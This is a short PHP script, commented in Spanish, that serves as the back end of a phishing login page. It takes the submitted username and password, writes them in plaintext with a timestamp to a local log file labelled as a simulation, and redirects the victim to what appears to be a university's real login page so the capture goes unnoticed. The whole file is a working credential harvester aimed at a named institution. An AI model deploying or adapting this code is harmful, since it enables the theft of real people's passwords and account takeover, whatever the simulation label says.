<?php

date_default_timezone_set('America/Tegucigalpa');

// 1. Recibir los datos enviados por el formulario HTML
$usuario = isset($_POST['usuario']) ? $_POST['usuario'] : 'No provisto';
$clave = isset($_POST['clave']) ? $_POST['clave'] : 'No provisto';


// Se añade la fecha actual para el reporte
$fecha = date('Y-m-d H:i:s');
$linea_registro = "[" . $fecha . "] Usuario capturado: " . $usuario . " | Clave enviada: " . $clave . "\n";

// 3. Guardar el resultado en un archivo de texto local llamado 'registro_simulacion.txt'
// FILE_APPEND evita que se borren los intentos anteriores
file_put_contents('registro_simulacion.txt', $linea_registro, FILE_APPEND);

// 4. Redirección inmediata a la pagina oficial
header("Location: https://login.sec.unicah.net/pages/login.php");
exit();
?>